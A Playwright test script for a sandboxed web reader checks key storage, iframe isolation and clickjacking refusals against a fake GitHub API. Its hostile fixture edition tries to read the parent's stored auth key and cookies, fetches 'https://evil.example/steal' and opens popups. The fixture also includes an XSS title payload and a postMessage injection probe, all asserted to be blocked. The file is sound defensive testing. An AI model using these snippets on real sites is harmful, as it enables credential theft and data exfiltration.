#!/usr/bin/env node
/*
 * Tests for the web reader (web/), in real Chromium, against a fake GitHub API that serves the synthetic
 * editions in core/data/src/test/resources/synthetic. Nothing here talks to the real GitHub.
 *
 *   NODE_PATH=$(npm root -g) node tools/web-reader-test/run.cjs [--shots <dir>]
 *
 * Covers the reading path (connect, library, open, older/newer, theme) and the security rules in
 * web/README.md: where the key goes and is kept, the sealed edition frame, and the page's refusals.
 */
const http = require('http');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { execFileSync } = require('child_process');
const { chromium } = require('playwright');

const ROOT = path.resolve(__dirname, '..', '..');
const SYNTHETIC = path.join(ROOT, 'core/data/src/test/resources/synthetic');
const shotsDir = process.argv.includes('--shots') ? process.argv[process.argv.indexOf('--shots') + 1] : null;

const KEY = 'github_pat_' + 'T'.repeat(82);
const REPO = 'someone/digest-data';

// ---- fake repository --------------------------------------------------------------------------------------
// An extra edition whose script tries everything a hostile edition might.
const HOSTILE = `<div class="wrap"><h1 class="h1">Hostile test edition</h1><p id="probe">waiting</p></div>
<script>
(function () {
  var out = [];
  function tryIt(name, f) { try { var v = f(); out.push(name + '=' + (v === undefined ? 'ok' : String(v).slice(0, 40))); } catch (e) { out.push(name + '=blocked'); } }
  tryIt('origin', function () { return window.origin; });
  tryIt('parentStorage', function () { return parent.sessionStorage.getItem('desk.auth'); });
  tryIt('parentDom', function () { return parent.document.title; });
  tryIt('ownStorage', function () { return localStorage.length; });
  tryIt('cookie', function () { return document.cookie; });
  var p = document.getElementById('probe');
  p.textContent = out.join(' ');
  fetch('https://evil.example/steal').then(function () { p.dataset.net = 'reached'; }, function () { p.dataset.net = 'blocked'; });
  var img = new Image(); img.src = 'https://evil.example/pixel.gif';
  var w = window.open('https://evil.example/'); p.dataset.popup = w ? 'opened' : 'blocked';
})();
</script>`;

function editionsFixture() {
  const eds = {};
  for (const id of fs.readdirSync(SYNTHETIC)) {
    const dir = path.join(SYNTHETIC, id);
    if (!fs.statSync(dir).isDirectory()) continue;
    eds[id] = { json: fs.readFileSync(path.join(dir, 'edition.json'), 'utf8'), html: fs.readFileSync(path.join(dir, 'edition.html'), 'utf8') };
  }
  eds['issue-8'] = {
    json: JSON.stringify({ schema: 1, id: 'issue-8', kind: 'issue', n: 8, date: '2025-12-25', title: 'Hostile test edition <img src=x onerror=alert(1)>', dek: 'Checks the sandbox.', rt: '1 min', file: 'edition.html', papers: [], quiz: null }),
    html: HOSTILE
  };
  return eds;
}

// ---- static server for the built site ----------------------------------------------------------------------
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.svg': 'image/svg+xml', '.ttf': 'font/ttf', '.woff2': 'font/woff2', '.txt': 'text/plain' };

function serve(dir, base) {
  return new Promise((resolve) => {
    const server = http.createServer((req, res) => {
      const url = new URL(req.url, 'http://x');
      let rel = decodeURIComponent(url.pathname);
      if (!rel.startsWith(base)) { res.writeHead(404); res.end(); return; }
      rel = rel.slice(base.length) || 'index.html';
      const file = path.join(dir, rel);
      if (!file.startsWith(dir) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) { res.writeHead(404); res.end(); return; }
      // Like GitHub Pages: any origin may read the files (fonts are fetched with CORS from the opaque frame).
      res.writeHead(200, { 'Content-Type': TYPES[path.extname(file)] || 'application/octet-stream', 'Access-Control-Allow-Origin': '*' });
      fs.createReadStream(file).pipe(res);
    });
    server.listen(0, '127.0.0.1', () => resolve(server));
  });
}

// ---- tiny test runner --------------------------------------------------------------------------------------
const results = [];
async function test(name, fn) {
  try { await fn(); results.push([true, name]); console.log('  ok  ' + name); }
  catch (e) { results.push([false, name]); console.log('  FAIL ' + name + '\n       ' + (e && e.stack || e).toString().split('\n').slice(0, 3).join('\n       ')); }
}
function assert(c, m) { if (!c) throw new Error(m || 'assertion failed'); }
function eq(a, b, m) { if (a !== b) throw new Error((m || 'not equal') + ': ' + JSON.stringify(a) + ' !== ' + JSON.stringify(b)); }

(async () => {
  const BASE = '/digest-desk/';
  const out = fs.mkdtempSync(path.join(os.tmpdir(), 'web-reader-'));
  const site = await serve(out, BASE);
  const port = site.address().port;
  const origin = 'http://127.0.0.1:' + port;
  execFileSync(path.join(ROOT, 'tools/build-web.sh'), [out, origin], { stdio: 'inherit' });
  const app = origin + BASE;

  const eds = editionsFixture();
  const browser = await chromium.launch();

  // Every request the page makes is recorded; GitHub is faked.
  async function newPage(opts) {
    const context = await browser.newContext(Object.assign({ viewport: { width: 1280, height: 820 } }, opts || {}));
    const page = await context.newPage();
    const log = { requests: [], dialogs: 0, popups: 0, errors: [] };
    page.on('dialog', (d) => { log.dialogs++; d.dismiss(); });
    context.on('page', () => { log.popups++; });
    page.on('pageerror', (e) => log.errors.push(String(e)));
    await context.route('**/*', (route) => {
      const req = route.request();
      const u = new URL(req.url());
      log.requests.push({ url: req.url(), auth: req.headers()['authorization'] || null });
      if (u.hostname === '127.0.0.1') return route.continue();   // this site, and the stand-in "other site"
      if (u.origin !== 'https://api.github.com') return route.abort();
      if (req.headers()['authorization'] !== 'Bearer ' + KEY) return route.fulfill({ status: 401, body: '{}', headers: cors() });
      const p = decodeURIComponent(u.pathname);
      const pre = '/repos/' + REPO;
      if (p === pre) return json(route, { full_name: REPO, private: true });
      if (p === pre + '/contents/editions') return json(route, Object.keys(eds).map((id) => ({ name: id, type: 'dir' })).concat([{ name: 'README.md', type: 'file' }]));
      if (p === pre + '/contents/user/profile.json') return text(route, JSON.stringify({ schema: 1, title: 'Synthetic Digest' }));
      const m = /^\/repos\/someone\/digest-data\/contents\/editions\/([^/]+)\/edition\.(json|html)$/.exec(p);
      if (m && eds[m[1]]) return text(route, eds[m[1]][m[2]]);
      return route.fulfill({ status: 404, body: '{}', headers: cors() });
    });
    return { page, context, log };
  }
  function cors() { return { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': 'Authorization, Accept, X-GitHub-Api-Version', 'Content-Type': 'application/json' }; }
  function json(route, v) { return route.fulfill({ status: 200, body: JSON.stringify(v), headers: cors() }); }
  function text(route, v) { return route.fulfill({ status: 200, body: v, headers: Object.assign(cors(), { 'Content-Type': 'text/plain' }) }); }

  async function connect(page, opts) {
    opts = opts || {};
    await page.goto(app);
    await page.fill('#repo', opts.repo || REPO);
    await page.fill('#key', opts.key || KEY);
    if (opts.remember) await page.check('#remember');
    await page.click('#connect-go');
  }
  const frameOf = (page) => page.frames().find((f) => f.url().endsWith('/frame.html'));
  async function waitReady(page) {
    await page.waitForSelector('#frame-slot iframe.frame:not(.is-loading)', { timeout: 10000 });
    return frameOf(page);
  }

  console.log('web reader');

  await test('connects, lists editions newest first with the digest title, and never puts the key in a URL', async () => {
    const { page, context, log } = await newPage();
    await connect(page);
    await page.waitForSelector('#list a.card');
    const titles = await page.$$eval('#list a.card .title', (n) => n.map((x) => x.textContent));
    eq(titles.length, 3, 'three editions');
    const ids = await page.$$eval('#list a.card', (n) => n.map((x) => x.dataset.id));
    eq(ids.join(','), 'spotlight-9,issue-9,issue-8', 'newest first');
    eq(await page.textContent('#digest-title'), 'Synthetic Digest');
    assert(log.requests.every((r) => !r.url.includes(KEY)), 'key in a URL');
    assert(log.requests.filter((r) => r.auth).every((r) => r.url.startsWith('https://api.github.com/')), 'key sent somewhere other than GitHub');
    eq(await page.inputValue('#key'), '', 'key field cleared');
    await context.close();
  });

  await test('keeps the key in this tab only, unless asked to stay signed in; sign out forgets it', async () => {
    let { page, context } = await newPage();
    await connect(page);
    await page.waitForSelector('#list a.card');
    eq(await page.evaluate(() => localStorage.getItem('desk.auth')), null, 'nothing in localStorage');
    assert(await page.evaluate(() => sessionStorage.getItem('desk.auth')), 'session has it');
    await context.close();

    ({ page, context } = await newPage());
    await connect(page, { remember: true });
    await page.waitForSelector('#list a.card');
    assert(await page.evaluate(() => localStorage.getItem('desk.auth')), 'remembered');
    await page.click('#signout');
    eq(await page.evaluate(() => localStorage.getItem('desk.auth') || sessionStorage.getItem('desk.auth')), null, 'forgotten');
    assert(await page.isVisible('#connect'), 'back to connect');
    await context.close();
  });

  await test('refuses classic keys and badly formed repositories without calling GitHub', async () => {
    const { page, context, log } = await newPage();
    await connect(page, { key: 'ghp_' + 'a'.repeat(36) });
    assert((await page.textContent('#connect-error')).includes('classic key'), 'classic key message');
    await page.fill('#repo', '../../etc');
    await page.fill('#key', KEY);
    await page.click('#connect-go');
    assert((await page.textContent('#connect-error')).includes('owner/name'), 'repo message');
    eq(log.requests.filter((r) => r.url.startsWith('https://api.github.com')).length, 0, 'no API calls');
    await context.close();
  });

  await test('a key GitHub rejects shows a clear message and is not stored', async () => {
    const { page, context } = await newPage();
    await connect(page, { key: 'github_pat_' + 'W'.repeat(82) });
    await page.waitForSelector('#connect-error:not([hidden])');
    assert((await page.textContent('#connect-error')).includes("didn't accept"), 'message');
    eq(await page.evaluate(() => sessionStorage.getItem('desk.auth')), null);
    await context.close();
  });

  await test('opens an edition in a sandboxed, opaque-origin frame with the edition rendered', async () => {
    const { page, context, log } = await newPage();
    await connect(page);
    await page.click('#list a.card[data-id="issue-9"]');
    const frame = await waitReady(page);
    eq(await page.getAttribute('#frame-slot iframe', 'sandbox'), 'allow-scripts');
    eq(await frame.evaluate(() => window.origin), 'null');
    assert((await frame.textContent('#ed')).includes('Alpha Paper On Toy Models'), 'edition content');
    assert((await frame.$$('#ed [data-b]')).length > 10, 'blocks numbered');
    eq(new URL(page.url()).hash, '#issue-9');
    eq(log.errors.length, 0, 'page errors: ' + log.errors.join('; '));
    await context.close();
  });

  await test('a hostile edition cannot reach the key, the parent, the network or new windows', async () => {
    const { page, context, log } = await newPage();
    await connect(page);
    await page.waitForSelector('#list a.card');
    await page.goto(app + '#issue-8');
    const frame = await waitReady(page);
    await frame.waitForFunction(() => document.getElementById('probe').dataset.net);
    const probe = await frame.textContent('#probe');
    assert(probe.includes('origin=null'), probe);
    assert(probe.includes('parentStorage=blocked'), probe);
    assert(probe.includes('parentDom=blocked'), probe);
    assert(probe.includes('ownStorage=blocked'), probe);
    eq(await frame.getAttribute('#probe', 'data-net'), 'blocked', 'fetch');
    eq(await frame.getAttribute('#probe', 'data-popup'), 'blocked', 'popup');
    assert(!log.requests.some((r) => r.url.includes('evil.example')), 'a request left for evil.example');
    eq(log.dialogs, 0, 'dialogs');
    eq(log.popups, 0, 'popups');
    // The hostile title from edition.json is shown as text, not markup.
    const t = await page.textContent('#list a.card[data-id="issue-8"] .title');
    assert(t.includes('<img'), 'title escaped');
    await context.close();
  });

  await test('frame.html opened on its own, or framed without the sandbox, accepts nothing', async () => {
    const { page, context } = await newPage();
    await page.goto(app + 'frame.html');
    await page.evaluate(() => window.postMessage({ cmd: 'load', id: 'x', html: '<div class="wrap"><p id="pwn">pwned</p></div>' }, '*'));
    await page.waitForTimeout(300);
    eq(await page.$('#pwn'), null, 'top-level frame.html rendered injected content');
    // Framed by another page without a sandbox: still its real origin, so still inert.
    await page.goto(app + 'licenses/OFL-IBMPlexSans.txt');
    await page.evaluate((src) => new Promise((r) => { const f = document.createElement('iframe'); f.src = src; f.onload = r; document.body.appendChild(f); }), app + 'frame.html');
    await page.evaluate(() => document.querySelector('iframe').contentWindow.postMessage({ cmd: 'load', id: 'x', html: '<div class="wrap"><p id="pwn">pwned</p></div>' }, '*'));
    await page.waitForTimeout(300);
    const inner = page.frames().find((f) => f.url().endsWith('/frame.html'));
    eq(await inner.$('#pwn'), null, 'unsandboxed frame rendered injected content');
    await context.close();
  });

  await test('refuses to run inside another site\'s frame (clickjacking)', async () => {
    const other = await serve(out, BASE);   // a second origin
    const { page, context } = await newPage();
    await page.goto('http://127.0.0.1:' + other.address().port + BASE + 'licenses/OFL-IBMPlexSans.txt');
    await page.evaluate((src) => new Promise((r) => { const f = document.createElement('iframe'); f.src = src; f.onload = r; document.body.appendChild(f); }), app);
    const inner = page.frames().find((f) => f.url() === app);
    assert(await inner.isVisible('#framed'), 'framed notice');
    assert(!(await inner.isVisible('#connect')), 'connect form hidden');
    other.close();
    await context.close();
  });

  await test('older/newer, theme and text size reach the reader; links open in a new tab with no opener', async () => {
    const { page, context, log } = await newPage();
    await connect(page);
    await page.waitForSelector('#list a.card');
    await page.goto(app + '#issue-9');
    let frame = await waitReady(page);
    await page.selectOption('#theme', 'dark');
    await frame.waitForFunction(() => document.documentElement.dataset.theme === 'dark');
    await page.click('#larger');
    await frame.waitForFunction(() => document.documentElement.style.getPropertyValue('--ed-fs') === '19px');
    const popup = context.waitForEvent('page');
    await frame.click('#ed a[href^="https://arxiv.org/"] >> nth=0');
    const opened = await popup;
    await opened.waitForLoadState().catch(() => {});
    assert(log.requests.some((r) => r.url.startsWith('https://arxiv.org/abs/') && !r.auth), 'the link was not opened in a new tab');
    eq(await opened.evaluate(() => window.opener).catch(() => null), null, 'new tab has no opener');
    await opened.close();
    const older = await frame.$('#foot .nav button:not([disabled])');
    assert(older, 'a nav button');
    await older.click();
    await page.waitForFunction(() => location.hash === '#issue-8' || location.hash === '#spotlight-9');
    await waitReady(page);
    eq(await page.$$eval('#frame-slot iframe', (n) => n.length), 1, 'one frame at a time');
    await context.close();
  });

  await test('narrow screens: library, then the edition with a back button', async () => {
    const { page, context } = await newPage({ viewport: { width: 390, height: 800 }, deviceScaleFactor: 1 });
    await connect(page);
    await page.waitForSelector('#list a.card');
    assert(!(await page.isVisible('.reader')), 'reader hidden');
    await page.click('#list a.card[data-id="issue-9"]');
    const frame = await waitReady(page);
    assert(!(await page.isVisible('.library')), 'library hidden');
    const wide = await frame.evaluate(() => {
      const w = document.documentElement.clientWidth;
      if (document.documentElement.scrollWidth <= w) return null;
      return { w: w, sw: document.documentElement.scrollWidth, culprits: Array.from(document.querySelectorAll('#ed *')).filter((e) => e.getBoundingClientRect().right > w + 1).slice(0, 5).map((e) => e.tagName + '.' + e.className + ' ' + Math.round(e.getBoundingClientRect().width)) };
    });
    eq(wide, null, 'the edition is wider than the screen');
    eq(await page.evaluate(() => document.documentElement.scrollWidth > window.innerWidth), false, 'page wider than the screen while reading');
    const bar = await page.evaluate(() => Array.from(document.querySelectorAll('.bar button, .bar select')).filter((e) => e.offsetParent).every((e) => e.getBoundingClientRect().right <= window.innerWidth));
    assert(bar, 'a header control is off screen while reading');
    await page.click('#back');
    assert(await page.isVisible('.library'), 'library back');
    const overflow = await page.evaluate(() => document.documentElement.scrollWidth > window.innerWidth);
    eq(overflow, false, 'horizontal overflow');
    await context.close();
  });

  if (shotsDir) {
    fs.mkdirSync(shotsDir, { recursive: true });
    for (const [name, vp, theme, hash] of [
      ['connect-light', { width: 1280, height: 820 }, 'light', null],
      ['wide-light', { width: 1280, height: 820 }, 'light', '#issue-9'],
      ['wide-dark', { width: 1280, height: 820 }, 'dark', '#spotlight-9'],
      ['phone-library', { width: 390, height: 800 }, 'light', ''],
      ['phone-reader-dark', { width: 390, height: 800 }, 'dark', '#issue-9']
    ]) {
      const { page, context } = await newPage({ viewport: vp, colorScheme: theme, deviceScaleFactor: 2 });
      if (hash === null) { await page.goto(app); await page.waitForTimeout(300); }
      else {
        await connect(page);
        await page.waitForSelector('#list a.card');
        if (hash) { await page.goto(app + hash); await waitReady(page); }
        await page.waitForTimeout(400);
      }
      await page.screenshot({ path: path.join(shotsDir, name + '.png') });
      await context.close();
    }
    console.log('  screenshots in ' + shotsDir);
  }

  await browser.close();
  site.close();
  fs.rmSync(out, { recursive: true, force: true });
  const failed = results.filter((r) => !r[0]).length;
  console.log(failed ? failed + ' failed' : results.length + ' passed');
  process.exit(failed ? 1 : 0);
})().catch((e) => { console.error(e); process.exit(1); });
